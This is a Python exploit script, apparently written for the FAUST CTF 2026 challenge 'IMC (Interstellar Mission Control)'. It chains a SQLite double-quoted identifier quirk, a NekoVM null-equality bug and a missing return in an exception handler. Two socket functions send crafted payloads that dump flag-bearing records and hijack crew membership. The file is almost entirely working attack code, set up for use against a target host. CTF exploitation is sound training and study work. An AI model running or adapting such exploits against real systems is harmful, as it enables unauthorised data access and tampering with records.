#!/usr/bin/env python3
"""
Asset: FAUST CTF 2026 - IMC (Interstellar Mission Control)
Technique: SQLite Double-Quoted Identifier Fallback + Catch Fallthrough + NekoVM null==null
Vulnerabilities:
  1. SQLite: SET crew = "age" resolves to column reference crew = age (MySQL compatibility)
  2. NekoVM: null == null evaluates to True in filter check
  3. Control flow: Missing 'return -1' in exception catch block
"""

import socket

def exploit_spaceship_dump(host, port=8080):
    """One-shot flag spaceship dump using null==null descriptor"""
    s = socket.create_connection((host, port))
    s.recv(1024)
    # Empty descriptor U0RS + 11 pipes produces empty WHERE clause, matching crew IS NULL
    payload = "TVNI|1|FETCH|0|probe|REQUEST|\nU0RS" + "|" * 11 + "\n"
    s.sendall(payload.encode())
    resp = s.recv(4096).decode()
    s.close()
    return resp

def exploit_crew_hijack(host, target_crew_id, port=8080):
    """Hijack crew membership via double-quote column reference"""
    s = socket.create_connection((host, port))
    s.recv(1024)
    # Sets age = target_crew_id, and crew = "age" -> resolves to crew = age
    payload = f"TVNI|2|UPDATE|0|probe|REQUEST|\nSURI|0|hacker|auth\nQkRS|0|hacker|{target_crew_id}|auth|age|\n"
    s.sendall(payload.encode())
    resp = s.recv(4096).decode()
    s.close()
    return resp

if __name__ == "__main__":
    print("[*] Exploit skeleton ready for target invocation.")
